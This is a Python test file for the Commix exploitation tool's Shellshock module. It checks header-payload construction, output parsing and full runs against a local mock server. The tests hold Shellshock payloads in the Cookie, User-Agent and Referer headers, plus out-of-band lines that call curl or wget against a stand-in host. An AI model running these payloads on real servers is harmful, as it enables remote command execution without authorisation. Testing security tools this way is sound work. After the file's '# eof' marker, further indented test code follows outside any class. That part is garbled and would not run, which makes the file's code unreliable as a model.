#!/usr/bin/env python
# encoding: UTF-8

"""
This file is part of Commix Project (https://commixproject.com).
Copyright (c) 2014-2026 Anastasios Stasinopoulos (@ancst).

This program is free software: you can redistribute it and/or modify
it under the terms of the GNU General Public License as published by
the Free Software Foundation, either version 3 of the License, or
(at your option) any later version.

For more see the file 'readme/COPYING' for copying permission.
"""

import os
import re
import shutil
import tempfile
import subprocess
import unittest
from unittest import mock

from src.utils import settings
from src.core.parse import cmdline as menu
from src.core.controller import checks
from src.core.requests import headers
from src.core.modules import modules_handler
from src.core.modules.shellshock import shellshock
from src.thirdparty.six.moves import urllib as _urllib
from tests.test_synthetic import Server, reply, run_commix

FIRST, SECOND = shellshock.shellshock_cves


def _refused(code):
  return _urllib.error.HTTPError("http://target.invalid/", code, "refused", {}, None)


class _Module(unittest.TestCase):
  """
  The module with the requests it would send answered by 'answer(request)'.
  """
  NAMES = ("SHELLSHOCK_OOB", "SHELLSHOCK_BOOLEAN", "OOB_CHANNEL", "OOB_TRANSPORT", "WARNED_HTTP_ERROR_CODES", "VERBOSITY_LEVEL")

  def setUp(self):
    self._settings = dict((_, getattr(settings, _)) for _ in self.NAMES)
    self._options = (menu.options.cookie, menu.options.agent, menu.options.oob)
    settings.SHELLSHOCK_OOB = settings.SHELLSHOCK_BOOLEAN = False
    settings.OOB_CHANNEL, settings.OOB_TRANSPORT, settings.WARNED_HTTP_ERROR_CODES, settings.VERBOSITY_LEVEL = None, "", set(), 0
    self.sent, self.printed = [], []
    self.answer = lambda request: None
    for patch in (mock.patch.object(shellshock.log_http_headers, "send_request", self._send),
                  mock.patch.object(settings, "print_data_to_stdout", lambda *a, **kw: self.printed.append(str(a[0]) if a else ""))):
      patch.start()
      self.addCleanup(patch.stop)

  def tearDown(self):
    for name, value in self._settings.items():
      setattr(settings, name, value)
    menu.options.cookie, menu.options.agent, menu.options.oob = self._options

  def _send(self, request):
    self.sent.append(request)
    return self.answer(request)


class ThePayloadTakesThePlaceOfTheUsersOwnValue(_Module):
  """
  A Referer given by the user went out in place of the payload, so a page run through that header was reported as safe.
  """
  OWN = ((settings.COOKIE, "cookie", "sid=1"), (settings.USER_AGENT, "agent", "mine/1"), (settings.REFERER, "referer", "http://own.invalid/"))

  def setUp(self):
    super().setUp()
    referer = menu.options.referer
    self.addCleanup(setattr, menu.options, "referer", referer)
    for _, option, value in self.OWN:
      setattr(menu.options, option, value)

  def test_in_the_one_header_it_is_sent_in(self):
    self.answer = lambda request: headers.do_check(request)
    for header, _, _ in self.OWN:
      del self.sent[:]
      shellshock._send_header_payload("http://target.invalid/", header, "PAYLOAD")
      for other, _, value in self.OWN:
        with self.subTest(payload=header, header=other):
          self.assertEqual("PAYLOAD" if other == header else value, checks.get_header(self.sent[0].headers, other))

  def test_the_users_value_is_never_touched(self):
    # An error on the way used to leave the payload in the Cookie or the User-Agent of every request after it.
    for error in (None, _refused(500), _refused(403), _urllib.error.URLError("down"), KeyboardInterrupt()):
      for header, _, _ in self.OWN:
        with self.subTest(error=error, header=header):
          during = []
          def answer(request):
            during.append([getattr(menu.options, option) for _, option, _ in self.OWN])
            if error is not None:
              raise error
          self.answer = answer
          try:
            shellshock._send_header_payload("http://target.invalid/", header, "PAYLOAD")
          except (_urllib.error.URLError, KeyboardInterrupt):
            pass
          own = [value for _, _, value in self.OWN]
          self.assertEqual([own], during)
          self.assertEqual(own, [getattr(menu.options, option) for _, option, _ in self.OWN])

  def test_a_request_without_a_payload_is_as_it_was(self):
    request = _urllib.request.Request("http://target.invalid/")
    headers.do_check(request)
    for header, _, value in self.OWN:
      self.assertEqual(value, checks.get_header(request.headers, header))


class TheMarkerIsReadWhereTheTargetPutsIt(_Module):
  """
  A page that starts Bash once its headers are out gives the marker in its body, where it was not looked for.
  """
  def _found(self, page, header=None, code=None):
    response = mock.Mock(info=lambda: {FIRST: header} if header else {})
    with mock.patch.object(checks, "process_page_content", lambda response, action=None: page):
      return shellshock._marker_returned(response, FIRST, "57")

  def test_as_a_header_or_in_the_body(self):
    self.assertTrue(self._found("page", "57"))
    self.assertTrue(self._found("page\n" + FIRST + ":57\n"))
    for page in ("page", "", None, FIRST, FIRST + ":58", "57", SECOND + ":57"):
      self.assertFalse(self._found(page), page)
    self.assertFalse(self._found("page", "58"))

  def test_no_response(self):
    for response in (None, False, True):
      self.assertFalse(shellshock._marker_returned(response, FIRST, "57"))

  def test_what_is_printed_is_not_in_the_payload(self):
    for cve in (FIRST, SECOND):
      for _ in range(200):
        command, printed = shellshock._marker(cve)
        self.assertNotIn(cve + ":" + printed, command)
      self.assertEqual(cve + ":" + printed, subprocess.check_output(["/bin/sh", "-c", command]).decode().strip())
      # A page that shows the header it was sent has not run it.
      self.assertFalse(self._found("you sent " + shellshock.shellshock_payloads(cve, command)))


class ARefusedHeaderIsAnAnswer(_Module):
  """
  Any status but a 500 or a 400 ended the run before the remaining headers were tried.
  """
  def _probe(self, code):
    def answer(request):
      raise _refused(code)
    self.answer = answer
    return shellshock._probe_header("http://target.invalid/", settings.COOKIE, "PAYLOAD")

  def test_every_status(self):
    for code in (400, 401, 403, 404, 406, 429, 500, 503, 999):
      self.assertFalse(self._probe(code), code)

  def test_it_is_said_once_where_it_is_not_what_a_failed_script_gives(self):
    for code, said in ((500, []), (400, []), (406, ["406"]), (406, ["406"])):
      self._probe(code)
      self.assertEqual(said, [_ for line in self.printed for _ in re.findall(r"HTTP error code '(\d+)", line)], code)

  def test_a_target_that_is_gone_is_not_a_refusal(self):
    def answer(request):
      raise _urllib.error.URLError("down")
    self.answer = answer
    with self.assertRaises(_urllib.error.URLError):
      shellshock._probe_header("http://target.invalid/", settings.COOKIE, "PAYLOAD")

  def test_the_out_of_band_payloads_go_on_too(self):
    from src.core.techniques.oob import oob_payloads
    seen = []
    class Channel(object):
      def new_payload(self):
        return "token", "host.invalid"
      def seen(self, token, protocol=None):
        return []
    def answer(request):
      seen.append(1)
      raise _refused(403)
    self.answer = answer
    with mock.patch.object(checks, "init_oob_channel", lambda: Channel()), mock.patch.object(oob_payloads, "transports", lambda: ["curl"]), mock.patch.object(settings, "OOB_TIMEOUT", 0):
      self.assertEqual((None, None, ""), shellshock._oob_probe("http://target.invalid/", [settings.COOKIE, settings.REFERER]))
    self.assertEqual(4, len(seen))


class ACommandIsSentOnce(_Module):
  """
  One that printed nothing was taken for one that was not found, and sent again under each folder it could be in.
  """
  def _run(self, cmd, output=""):
    def page(response, action=None):
      tag = re.search(r"echo ([A-Z]{6})\$\(", self.sent[-1].get_header("Referer")).group(1)
      return tag + output + tag + "\n"
    with mock.patch.object(checks, "process_page_content", page):
      return shellshock.cmd_exec("http://target.invalid/", cmd, FIRST, settings.REFERER, "")

  def test_with_and_without_output(self):
    for output in ("", "root"):
      del self.sent[:]
      self.assertEqual(output, self._run("touch x", output))
      self.assertEqual(1, len(self.sent))

  def test_the_folders_come_ahead_of_the_whole_command(self):
    for cmd in ("id", "id; pwd", "(id; pwd)", "nosuch || echo z"):
      self._run(cmd)
      self.assertIn("$(" + shellshock.SHELL_PATH + cmd + ")", self.sent[-1].get_header("Referer"))


class TheOutputIsReadOnceFromThePage(_Module):
  """
  A page may show the header it was sent as well, or start Bash more than once.
  """
  def _run(self, page):
    def shown(response, action=None):
      payload = self.sent[-1].get_header("Referer")
      return page(payload, re.search(r"echo ([A-Z]{6})\$\(", payload).group(1))
    with mock.patch.object(checks, "process_page_content", shown):
      return shellshock.cmd_exec("http://target.invalid/", "id", FIRST, settings.REFERER, "")

  def test_what_the_page_may_hold(self):
    for page in (lambda payload, tag: tag + "root" + tag + "\n",
                 lambda payload, tag: "you sent " + payload + "\n" + tag + "root" + tag + "\n",
                 lambda payload, tag: tag + "root" + tag + "\nyou sent " + payload + "\n",
                 lambda payload, tag: tag + "root" + tag + "\n" + tag + "root" + tag + "\n",
                 lambda payload, tag: "you sent " + payload + " " + tag + "root" + tag + "\n"):
      self.assertEqual("root", self._run(page))
    self.assertEqual("$(x) y", self._run(lambda payload, tag: tag + "$(x) y" + tag))

  def test_a_page_that_only_shows_the_header(self):
    self.assertFalse(self._run(lambda payload, tag: "you sent " + payload))


class NothingOutsideTheShellIsFoundBeforePathIsRead(_Module):
  """
  Bash runs the header before it has read PATH, so every payload that needs a program says where they are.
  """
  def test_the_folders_are_added_to_what_is_there(self):
    for given, expected in ((None, "/bin:/usr/bin"), ("", "/bin:/usr/bin"), ("/opt/x", "/opt/x:/bin:/usr/bin")):
      # An empty entry would be the folder of the page, whose own files would then be run.
      script = ("unset PATH; " if given is None else "PATH=" + given + "; ") + shellshock.SHELL_PATH + 'echo "$PATH"'
      self.assertEqual(expected, subprocess.check_output(["/bin/sh", "-c", script]).decode().strip())

  def test_a_question_for_each_variant(self):
    for cve, closing in ((FIRST, " || exit;"), (SECOND, " || exit; } ")):
      del self.sent[:]
      with mock.patch.object(checks, "process_page_content", lambda response, action=None: ""), mock.patch.object(checks, "boolean_oracle", lambda page, code: True), mock.patch.object(checks, "calibrate_boolean_oracle", lambda yes, no: True):
        self.answer = lambda request: mock.Mock(getcode=lambda: 200)
        shellshock._boolean_ask("http://target.invalid/", cve, settings.REFERER, ";[ 1 -eq 1 ];")
        shellshock._boolean_usable("http://target.invalid/", cve, settings.REFERER)
      self.assertEqual(3, len(self.sent))
      for request in self.sent:
        payload = request.get_header("Referer")
        # Without the last separator the group of the second one is never closed, and yes and no look the same.
        self.assertTrue(payload.endswith(closing), payload)
        self.assertEqual(shellshock.shellshock_payloads(cve, "\0").split("\0")[0], payload.split(shellshock.SHELL_PATH)[0])

  def test_an_out_of_band_command(self):
    settings.OOB_TRANSPORT = "curl"
    settings.OOB_CHANNEL = mock.Mock(new_payload=lambda: ("token", "host.invalid"), wait_for=lambda *a, **kw: [])
    for cve in (FIRST, SECOND):
      shellshock._oob_cmd_exec("http://target.invalid/", "id", cve, settings.REFERER)
      self.assertIn(" echo; " + shellshock.SHELL_PATH + "(id)|curl ", self.sent[-1].get_header("Referer"))


class OnlyAnImportedFunctionIsShellshock(_Module):
  """
  A page that hands the header to a shell itself runs the payload on any Bash, and on shells that are not Bash.
  """
  def _probe(self, runs):
    # What the page looks up belongs to the request that reached it, whichever that was.
    from src.core.techniques.oob import oob_payloads
    test, made = self, []
    class Channel(object):
      def new_payload(self):
        made.append("t" + str(len(made)) + "t")
        return made[-1], made[-1] + ".invalid"
      def _hit(self, token):
        return any(token in _.get_header("Referer") and runs(_.get_header("Referer")) for _ in test.sent if _.get_header("Referer"))
      def seen(self, token, protocol=None):
        return [token] if self._hit(token) else []
      def wait_for(self, token, timeout, protocol=None, until=None):
        return self.seen(token)
    with mock.patch.object(checks, "init_oob_channel", lambda: Channel()), mock.patch.object(oob_payloads, "transports", lambda: ["curl"]), mock.patch.object(checks, "oob_proof_holds", lambda hits, expected: bool(hits)):
      return shellshock._oob_probe("http://target.invalid/", [settings.REFERER])

  def test_out_of_band(self):
    for cve in (FIRST, SECOND):
      opening = shellshock.shellshock_payloads(cve, "\0").split("\0")[0]
      del self.sent[:]
      settings.SHELLSHOCK_OOB = False
      header, found, payload = self._probe(lambda sent: sent.startswith(opening))
      self.assertEqual((settings.REFERER, cve, True), (header, found, settings.SHELLSHOCK_OOB))
      self.assertTrue(payload.startswith(opening + " echo; " + shellshock.SHELL_PATH + "curl "), payload)

  def test_out_of_band_through_a_shell_of_the_page(self):
    self.assertEqual((None, FIRST, ""), self._probe(lambda sent: True))
    self.assertFalse(settings.SHELLSHOCK_OOB)
    self.assertEqual(1, sum("this is not '" + FIRST + "'" in _ for _ in self.printed))

  def test_the_control_opens_no_function(self):
    for cve in (FIRST, SECOND):
      payload, asked = shellshock.shellshock_payloads(cve, "echo x;"), []
      with mock.patch.object(shellshock, "_probe_header", lambda url, header, sent: asked.append(sent)):
        shellshock._runs_without_import("http://target.invalid/", settings.REFERER, payload, lambda answer: answer)
      self.assertEqual([payload.replace("() {", "(){", 1)], asked)
      self.assertFalse(asked[0].startswith("() {"))


class AStoredFindingIsTakenUpAsItWasMade(_Module):
  """
  Every resume sent the first variant and expected the output in the page, whichever way the finding had been made.
  """
  def _resume(self, payload, settled=None):
    settled = [] if settled is None else settled
    with mock.patch.object(shellshock, "_settle_output_channel", lambda url, cve, header, filename: settled.append((cve, header))):
      return shellshock._resume_finding("http://target.invalid/", settings.REFERER, payload, ""), settled

  def test_the_variant_and_how_the_output_is_read(self):
    for cve in (FIRST, SECOND):
      self.assertEqual((cve, [(cve, settings.REFERER)]), self._resume(shellshock.shellshock_payloads(cve, shellshock._marker(cve)[0])))
      # As the sessions of earlier versions hold it.
      self.assertEqual((cve, [(cve, settings.REFERER)]), self._resume(shellshock.shellshock_payloads(cve, "echo " + cve + ":Done;")))

  def test_one_made_out_of_band(self):
    from src.core.techniques.oob import oob_payloads
    for cve in (FIRST, SECOND):
      payload = shellshock.shellshock_payloads(cve, " echo; " + oob_payloads.reach_command("wget", "host.invalid", "1") + ";")
      settings.SHELLSHOCK_OOB, settings.OOB_TRANSPORT, menu.options.oob = False, "", True
      with mock.patch.object(checks, "init_oob_channel", lambda: object()):
        self.assertEqual((cve, []), self._resume(payload))
      self.assertEqual((True, "wget"), (settings.SHELLSHOCK_OOB, settings.OOB_TRANSPORT))
      # Without the option nothing listens, which is said rather than left to look like an empty output.
      settings.SHELLSHOCK_OOB, menu.options.oob = False, None
      del self.printed[:]
      self.assertEqual((cve, []), self._resume(payload))
      self.assertFalse(settings.SHELLSHOCK_OOB)
      self.assertEqual(1, sum("'--oob' is required" in _ for _ in self.printed))

  def test_a_channel_that_could_not_be_opened(self):
    menu.options.oob = True
    with mock.patch.object(checks, "init_oob_channel", lambda: None):
      self._resume(shellshock.shellshock_payloads(FIRST, " echo; curl http://host.invalid;"))
    self.assertFalse(settings.SHELLSHOCK_OOB)

  def test_where_the_page_shows_nothing_the_other_way_is_looked_for(self):
    for output, usable, expected in (("", True, True), ("", False, False), (None, True, False)):
      settings.SHELLSHOCK_BOOLEAN = False
      asked = []
      def ran(url, cmd, cve, header, filename):
        asked.append(cve)
        return cmd.split(" ")[1] if output is None else output
      with mock.patch.object(shellshock, "cmd_exec", ran), mock.patch.object(shellshock, "_boolean_usable", lambda *a: usable):
        shellshock._settle_output_channel("http://target.invalid/", SECOND, settings.REFERER, "")
      self.assertEqual(([SECOND], expected), (asked, settings.SHELLSHOCK_BOOLEAN))


def _marker_of(payload):
  asked = re.search(r"echo (CVE-[\d-]+):\$\(\((\d+)\+(\d+)\)\);", payload)
  return (asked.group(1), str(int(asked.group(2)) + int(asked.group(3)))) if asked else None


class TheWholeSweepAgainstAPage(unittest.TestCase):
  """
  A page one header of which is run by one of the two variants, and which refuses a function in the Cookie.
  """
  def _page(self, variant, refuses=None, header="User-Agent", in_body=False):
    opening = shellshock.shellshock_payloads(variant, "\0").split("\0")[0]
    def respond(handler, number):
      agent, cookie = handler.headers.get(header) or "", handler.headers.get("Cookie") or ""
      if refuses and cookie.startswith("() {"):
        return reply(handler, "refused", code=refuses)
      if agent.startswith(opening):
        marker = _marker_of(agent)
        if marker:
          return reply(handler, "page\n" + ":".join(marker) + "\n") if in_body else reply(handler, "page", headers=(marker,))
        ran = re.search(r"echo ([A-Z]{6})\$\(.*?echo (\w+)\)\1", agent)
        if ran:
          return reply(handler, ran.group(1) + ran.group(2) + ran.group(1) + "\n")
      return reply(handler, "page")
    return respond

  def test_a_refused_cookie_does_not_hide_the_header_after_it(self):
    for code in (403, 500):
      with self.subTest(code=code), Server(self._page(FIRST, code)) as server:
        said = run_commix(["-u", server.url("/cgi-bin/status.cgi"), "--module=shellshock", "--os-cmd=echo hi"], timeout=120)
        self.assertIn("Execution output: 'hi'", said)
        # How the output is read back is settled before the command is sent.
        self.assertEqual(["probe", "hi"], [_ if _ == "hi" else "probe" for request in server.requests for _ in re.findall(r"; echo (\w+)\)[A-Z]{6}", request["headers"].get("user-agent", ""))])
        # The payload of the refused header is not carried by the requests for the ones after it.
        self.assertFalse([_ for _ in server.requests if _["headers"].get("cookie", "").startswith("() {") and _["headers"].get("user-agent", "").startswith("() {")])

  def test_a_header_the_user_gave_a_value_for(self):
    own = "http://own.invalid/"
    for given in (["--referer=" + own], ["-HReferer: " + own]):
      with self.subTest(given=given), Server(self._page(SECOND, header="Referer")) as server:
        said = run_commix(["-u", server.url("/cgi-bin/status.cgi"), "--module=shellshock", "--os-cmd=echo hi"] + given, timeout=120)
        self.assertIn("Referer HTTP Header appears to be injectable", said)
        self.assertIn("Execution output: 'hi'", said)
        # Beside a payload in another header it is still the user's.
        self.assertEqual({own}, set(_["headers"].get("referer") for _ in server.requests if _["headers"].get("user-agent", "").startswith("() {")))

  def test_a_page_that_starts_bash_after_its_headers(self):
    for variant in (FIRST, SECOND):
      with self.subTest(variant=variant), Server(self._page(variant, in_body=True)) as server:
        said = run_commix(["-u", server.url("/cgi-bin/status.cgi"), "--module=shellshock", "--os-cmd=echo hi"], timeout=120)
        self.assertIn("echo " + variant + ":", said)
        self.assertIn("Execution output: 'hi'", said)

  def test_a_page_that_runs_the_header_itself(self):
    def respond(handler, number):
      agent = handler.headers.get("User-Agent") or ""
      marker = _marker_of(agent) if re.match(r"\(\) ?\{ :; \}; ", agent) else None
      reply(handler, "page", headers=(marker,) if marker else ())
    with Server(respond) as server:
      said = run_commix(["-u", server.url("/cgi-bin/status.cgi"), "--module=shellshock", "--os-cmd=echo hi"], timeout=120)
    self.assertIn("The target runs the 'User-Agent' header even when it holds no function", said)
    self.assertIn("appear to be not vulnerable to Shellshock.", said)
    self.assertNotIn("Payload:", said)
    self.assertNotIn("Execution output", said)

  def test_a_resumed_second_variant_gives_its_output(self):
    kept = tempfile.mkdtemp()
    try:
      with Server(self._page(SECOND)) as server:
        for cmd in ("hi", "again"):
          said = run_commix(["-u", server.url("/cgi-bin/status.cgi"), "--module=shellshock", "--os-cmd=echo " + cmd], timeout=120, output_dir=kept)
          self.assertIn("Execution output: '" + cmd + "'", said)
    finally:
      shutil.rmtree(kept)


if __name__ == '__main__':
  unittest.main()

# eof

  def test_what_one_target_was_sent_does_not_reach_the_next(self):
    row = "=" * 54
    with Server(self._page(FIRST)) as first, Server(self._page(FIRST)) as second:
      log = tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False)
      try:
        for server, own in ((first, "User-Agent: first\nCookie: sess=first\n"), (second, "")):
          log.write(row + "\n10:20:30  " + server.url("") + "  [127.0.0.1]\n" + row + "\nGET /cgi-bin/status.cgi HTTP/1.1\nHost: 127.0.0.1:" + str(server.port) + "\n" + own + "\n" + row + "\n\n\n")
        log.close()
        said = run_commix(["-l", log.name, "--module=shellshock", "--os-cmd=echo hi"], timeout=120)
      finally:
        os.unlink(log.name)
    self.assertEqual(2, said.count("Execution output: 'hi'"), said)
    self.assertTrue([_ for _ in first.requests if _["headers"].get("cookie") == "sess=first"])
    self.assertFalse([_["headers"] for _ in second.requests if "first" in str(_["headers"])])


class ASuggestedSweepDoesNotTakeThePlaceOfTheParameters(unittest.TestCase):
  """
  At the address of a known CGI script the module is suggested, and the run ended with it: a parameter was never tested.
  """
  def _run(self, *arguments, **kwargs):
    path = kwargs.get("path", "/cgi-bin/status.cgi?x=1")
    with Server(kwargs.get("page") or (lambda h, n: reply(h, "page"))) as server:
      said = run_commix(["-u", server.url(path), "--technique=r", "--skip-heuristics", "--skip-waf", "--os=unix"] + list(arguments), timeout=120)
    headers = [name for name in ("cookie", "user-agent", "referer") if any(_["headers"].get(name, "").startswith("() {") for _ in server.requests)]
    return said, headers, any("x=1" in _["path"] and _["path"] != path for _ in server.requests)

  def test_the_parameters_are_tested_after_it(self):
    said, headers, parameter = self._run()
    self.assertEqual((["cookie", "user-agent", "referer"], True), (headers, parameter))
    self.assertIn("[warning] All tested HTTP headers appear to be not vulnerable to Shellshock.", said)
    self.assertIn("All tested parameters do not appear to be injectable.", said)

  def test_nothing_is_suggested_where_something_else_was_named(self):
    for given in (("-p", "x"), ("--skip=cookie,user-agent,referer",)):
      with self.subTest(given=given):
        said, headers, parameter = self._run(*given)
        self.assertEqual(([], True), (headers, parameter))
        self.assertNotIn("Shellshock", said)
    said, headers, parameter = self._run(path="/cgi-bin/status.cgi?x=1*")
    self.assertEqual([], headers)
    self.assertNotIn("Shellshock", said)

  def test_a_header_named_beside_a_parameter(self):
    self.assertEqual((["referer"], True), self._run("-p", "x,referer")[1:])

  def test_one_asked_for_by_name_is_all_that_is_tested(self):
    said, headers, parameter = self._run("--module=shellshock")
    self.assertEqual((["cookie", "user-agent", "referer"], False), (headers, parameter))
    self.assertIn("[critical] All tested HTTP headers appear to be not injectable.", said)

  def test_a_sweep_that_was_cut_short(self):
    kept = settings.SHELLSHOCK_SUGGESTED, menu.options.shellshock
    try:
      for suggested in (True, False):
        settings.SHELLSHOCK_SUGGESTED, menu.options.shellshock = suggested, True
        with mock.patch.object(shellshock, "shellshock_handler", return_value=None) as sweep:
          if suggested:
            modules_handler.load_modules("http://target.invalid/", "GET", "log")
          else:
            self.assertRaises(SystemExit, modules_handler.load_modules, "http://target.invalid/", "GET", "log")
        self.assertEqual(1, sweep.call_count)
        self.assertEqual(not suggested, menu.options.shellshock)
    finally:
      settings.SHELLSHOCK_SUGGESTED, menu.options.shellshock = kept

  def test_a_finding_ends_the_run(self):
    said, headers, parameter = self._run("--os-cmd=echo hi", page=TheWholeSweepAgainstAPage()._page(FIRST))
    self.assertIn("Execution output: 'hi'", said)
    self.assertFalse(parameter)

  def test_a_marker(self):
    names = ("CUSTOM_INJECTION_MARKER", "USER_AGENT_INJECTION", "REFERER_INJECTION", "HOST_INJECTION")
    kept = [getattr(settings, _) for _ in names] + [settings.INJECTION_MARKER_LOCATION.COOKIE]
    try:
      for place, wanted in (("USER_AGENT_INJECTION", True), ("REFERER_INJECTION", True), ("HOST_INJECTION", False), (None, True)):
        for name in names:
          setattr(settings, name, name in ("CUSTOM_INJECTION_MARKER", place))
        settings.INJECTION_MARKER_LOCATION.COOKIE = place is None
        self.assertEqual(wanted, checks.shellshock_headers_wanted(), place)
    finally:
      for name, value in zip(names, kept):
        setattr(settings, name, value)
      settings.INJECTION_MARKER_LOCATION.COOKIE = kept[-1]
